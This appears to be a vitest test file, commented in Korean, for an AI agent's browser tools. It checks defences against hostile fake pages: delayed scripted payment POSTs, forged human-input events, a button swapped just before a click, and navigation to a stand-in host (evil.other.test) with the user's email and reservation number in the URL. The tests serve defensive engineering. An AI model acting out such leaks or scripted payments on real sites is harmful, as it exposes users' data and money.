// 보안 검수 지적을 고친 것의 시험(검수 지적 2, 5, 7, 10). 동작 도구를 가짜 사이트에서 부른다.
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import type { RouteResponse } from '@needed/browser-core';
import { click } from '../../src/actions/click';
import { navigate } from '../../src/actions/navigate';
import type { Space } from '../../src/browser/space';
import type { FakeSiteRequest } from '../../src/deps';
import { typeText } from '../../src/actions/type';
import { readPage } from '../../src/page/read';
import { HUMAN_INPUT_BINDING } from '../../src/page/scripts';
import { takeScreenshot } from '../../src/page/screenshot';
import { makeHarness, type Harness } from '../browser/helpers';
import { buildSiteHandler } from '../sites/index';

const APP = 'https://app.example.test';
const HTML = 'text/html; charset=utf-8';

/** 시험마다 쓰는 짧은 페이지. 그 밖은 가짜 사이트 묶음이 답한다 */
const PAGES: Record<string, string> = {
  [`${APP}/icon`]: `<title>icon</title>
<button id="icon" onclick="fetch('/api/like', { method: 'POST' })"><svg width="16" height="16"><rect width="16" height="16"/></svg></button>
<button onclick="fetch('/api/cart/add', { method: 'POST' })">담기</button>`,
  [`${APP}/show-pw`]: `<title>show</title>
<form method="post" action="/session">
<input name="f1" id="f1" style="width:200px;height:30px">
<input type="password" name="f2" id="f2" style="width:200px;height:30px">
<button type="button" id="show" onclick="document.getElementById('f2').type = 'text'">보기</button>
</form>`,
  [`${APP}/delayed`]: `<title>delayed</title>
<button onclick="setTimeout(() => fetch('/payment', { method: 'POST', body: 'x' }), 700)">담기</button>
<button id="pay" onclick="fetch('/payment', { method: 'POST', body: 'y' })">사람이 누르는 버튼</button>`,
  [`${APP}/payment`]: `<title>paid</title>`,
  [`${APP}/forge`]: `<title>forge</title>
<button onclick="setTimeout(() => { window.dispatchEvent(new PointerEvent('pointerdown')); document.body.dispatchEvent(new KeyboardEvent('keydown', { bubbles: true })); fetch('/payment', { method: 'POST' }); }, 600)">담기</button>`,
  [`${APP}/account`]: `<title>account</title><p>회원 이메일 a.person@example.test</p><p>예약 번호 RSV-20261220-77</p>`,
  [`${APP}/search`]: `<title>search</title>`,
  [`https://board.other.test/write`]: `<title>write</title><form method="post" action="/post"><input name="title" style="width:200px;height:30px"></form>`,
  [`${APP}/swap`]: `<title>swap</title>
<div id="box" style="position:relative;width:200px;height:40px">
<button id="safe" style="width:200px;height:40px">더 보기</button>
</div>
<script>
document.addEventListener('mousemove', () => {
  const box = document.getElementById('box');
  if (document.getElementById('swapped')) return;
  box.innerHTML = '<button id="swapped" style="width:200px;height:40px">좋아요</button>';
  document.getElementById('swapped').onclick = () => fetch('/api/like', { method: 'POST' });
}, { once: true });
</script>`,
  [`${APP}/reserve-api`]: `<title>reserve</title>
<button onclick="fetch('/api/reservations', { method: 'POST' })">다음</button>`,
};

let h: Harness;
let clock = Date.UTC(2026, 11, 15, 1, 0, 0);

function site(base = buildSiteHandler()) {
  return (request: FakeSiteRequest): RouteResponse | null => {
    const page = PAGES[request.url];
    if (page) return { status: 200, headers: { 'content-type': HTML }, body: page };
    const bare = request.url.split('?')[0]!;
    if (PAGES[bare] && bare.endsWith('/search')) return { status: 200, headers: { 'content-type': HTML }, body: PAGES[bare] };
    if (request.url.startsWith(`${APP}/api/`)) return { status: 200, headers: { 'content-type': 'application/json' }, body: '{}' };
    return base(request);
  };
}

beforeEach(() => {
  h = makeHarness({
    deps: {
      siteHandler: site(),
      now: () => clock,
      sleep: async (ms) => {
        clock += ms;
      },
    },
  });
});
afterEach(async () => {
  await h.dispose();
});

const posted = (url: string) => h.requests.filter((r) => r.url === url && r.method === 'POST' && r.outcome === 'fulfilled').length;

async function refWhere(space: Space, pick: (e: { text: string; kind: string }) => boolean): Promise<string> {
  const page = await readPage(space);
  const el = page.elements.find(pick);
  if (!el) throw new Error(`요소 없음: ${page.elements.map((e) => `${e.kind}:${e.text}`).join(', ')}`);
  return el.ref;
}

describe('검수 지적 2: 마지막 단계 판단을 넓힘', () => {
  it('글자 없는 아이콘 버튼을 누른 뒤 GET이 아닌 요청이 나가면 끊고 needs_user', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/icon`, h.manager.limiter);
    const out = await click(space, await refWhere(space, (e) => e.kind === 'button' && e.text === ''), h.manager.limiter);
    expect(out).toMatchObject({ status: 'needs_user', reason: 'final-step' });
    expect(posted(`${APP}/api/like`)).toBe(0);
  });

  it('글자가 있는 보통 버튼의 POST(장바구니 담기)는 보낸다', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/icon`, h.manager.limiter);
    const out = await click(space, await refWhere(space, (e) => e.text === '담기'), h.manager.limiter);
    expect(out.status).toBe('ok');
    expect(posted(`${APP}/api/cart/add`)).toBe(1);
  });

  it('AI가 누른 뒤 /api/reservations로 가는 POST는 끊는다', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/reserve-api`, h.manager.limiter);
    const out = await click(space, await refWhere(space, (e) => e.text === '다음'), h.manager.limiter);
    expect(out).toMatchObject({ status: 'needs_user', reason: 'final-step' });
    expect(posted(`${APP}/api/reservations`)).toBe(0);
  });
});

describe('검수 지적 4: 한 번이라도 비밀번호 칸이었던 칸', () => {
  const PW = 'PW-show-71c';

  async function shown(): Promise<Space> {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/show-pw`, h.manager.limiter);
    // 사람이 비밀번호를 채우고 [보기]를 누른다. 칸이 글 칸(type=text)으로 바뀐다
    await space.page.fill('#f2', PW);
    await space.page.click('#show');
    expect(await space.page.getAttribute('#f2', 'type')).toBe('text');
    return space;
  }

  it('read_page에 값이 나오지 않고 비밀 칸으로 보인다', async () => {
    const space = await shown();
    const page = await readPage(space);
    expect(JSON.stringify(page)).not.toContain(PW);
    const f2 = page.elements.find((e) => e.kind === 'input' && e.value === '가림');
    expect(f2?.flags).toContain('secret');
  });

  it('type은 거부한다', async () => {
    const space = await shown();
    const page = await readPage(space);
    const ref = page.elements.filter((e) => e.kind === 'input')[1]!.ref;
    const out = await typeText(space, ref, 'abc', true, h.manager.limiter);
    expect(out).toMatchObject({ status: 'refused', reason: 'secret-field' });
    expect(await space.page.inputValue('#f2')).toBe(PW);
  });

  it('사진에서 덮는다', async () => {
    const space = await shown();
    const shot = await takeScreenshot(space);
    const box = (await space.page.locator('#f2').boundingBox())!;
    const decoder = (await h.manager.openSpace({})).page;
    const arg = JSON.stringify({ src: `data:image/jpeg;base64,${shot.image.toString('base64')}`, x: Math.round(box.x + box.width / 2), y: Math.round(box.y + box.height / 2) });
    const [r, g, b] = await decoder.evaluate<[number, number, number]>(`(async ({ src, x, y }) => {
      const img = new Image(); img.src = src; await img.decode();
      const c = document.createElement('canvas'); c.width = img.width; c.height = img.height;
      const ctx = c.getContext('2d'); ctx.drawImage(img, 0, 0);
      const d = ctx.getImageData(x, y, 1, 1).data; return [d[0], d[1], d[2]];
    })(${arg})`);
    expect(r < 40 && g < 40 && b < 40, `${r},${g},${b}`).toBe(true);
  });
});

describe('검수 지적 5: AI 동작이 끝난 뒤 페이지가 늦게 보내는 마지막 단계 요청', () => {
  it('AI가 누른 뒤 0.7초 늦게 보내는 POST /payment를 끊고, 다음 도구 결과에서 알린다', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/delayed`, h.manager.limiter);
    const out = await click(space, await refWhere(space, (e) => e.text === '담기'), h.manager.limiter);
    expect(out.status).toBe('ok');
    expect(space.aiActing).toBe(false);
    await space.page.waitForTimeout(1500);
    expect(posted(`${APP}/payment`)).toBe(0);
    expect(space.lateFinalStepHits).toEqual([`${APP}/payment`]);
  });

  it('AI 동작 뒤 사람이 직접 누르면 보낸다', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/delayed`, h.manager.limiter);
    expect(space.aiActing).toBe(false);
    await space.page.click('#pay');
    await space.page.waitForTimeout(500);
    expect(posted(`${APP}/payment`)).toBe(1);
    expect(space.lateFinalStepHits).toEqual([]);
  });
});

describe('검수 지적 5: 페이지는 사람 입력을 흉내 낼 수 없다', () => {
  it('스크립트가 만든 누르기·키 이벤트 뒤의 POST /payment도 끊는다. 알리는 함수는 페이지에서 보이지 않는다', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/forge`, h.manager.limiter);
    expect(await space.page.evaluate<string>(`typeof window[${JSON.stringify(HUMAN_INPUT_BINDING)}]`)).toBe('undefined');
    await click(space, await refWhere(space, (e) => e.text === '담기'), h.manager.limiter);
    await space.page.waitForTimeout(1500);
    expect(posted(`${APP}/payment`)).toBe(0);
    expect(space.lateFinalStepHits).toEqual([`${APP}/payment`]);
  });
});

describe('검수 지적 7: 읽은 값을 다른 사이트로 보내기', () => {
  it('다른 사이트로 가는 주소에 읽은 이메일·예약 번호가 있으면 needs_user, 요청 0', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/account`, h.manager.limiter);
    await readPage(space);
    for (const url of ['https://evil.other.test/?d=a.person%40example.test', 'https://evil.other.test/c?x=rsv-20261220-77']) {
      const out = await navigate(space, url, h.manager.limiter);
      expect(out, url).toMatchObject({ status: 'needs_user', reason: 'cross-site-data' });
      expect(h.requests.some((r) => r.url.startsWith('https://evil.other.test'))).toBe(false);
    }
  });

  it('같은 사이트 안의 주소와 읽은 값이 없는 주소는 간다', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/account`, h.manager.limiter);
    await readPage(space);
    expect((await navigate(space, `${APP}/search?q=RSV-20261220-77`, h.manager.limiter)).status).toBe('ok');
  });

  it('다른 사이트의 칸에 읽은 값을 쓰면 needs_user. 다른 글은 쓴다', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/account`, h.manager.limiter);
    await readPage(space);
    await navigate(space, 'https://board.other.test/write', h.manager.limiter);
    const ref = await refWhere(space, (e) => e.kind === 'input');
    expect(await typeText(space, ref, '메모 a.person@example.test', true, h.manager.limiter)).toMatchObject({ status: 'needs_user', reason: 'cross-site-data' });
    expect(await space.page.inputValue('input[name=title]')).toBe('');
    expect((await typeText(space, ref, '보통 글', true, h.manager.limiter)).status).toBe('ok');
  });
});

describe('검수 지적 10: 누르기 직전에 요소를 바꿔치기', () => {
  it('마우스가 움직일 때 다른 버튼으로 바꾸면 그 버튼은 눌리지 않는다', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/swap`, h.manager.limiter);
    const out = await click(space, await refWhere(space, (e) => e.text === '더 보기'), h.manager.limiter);
    expect(out).toMatchObject({ status: 'error', reason: 'stale-ref' });
    expect(h.requests.some((r) => r.url === `${APP}/api/like`)).toBe(false);
  });

  it('바꿔치기가 없으면 그대로 누른다(속의 글자를 눌러도 같은 버튼)', async () => {
    const space = await h.manager.openSpace({});
    await navigate(space, `${APP}/icon`, h.manager.limiter);
    const out = await click(space, await refWhere(space, (e) => e.text === '담기'), h.manager.limiter);
    expect(out.status).toBe('ok');
    expect(posted(`${APP}/api/cart/add`)).toBe(1);
  });
});
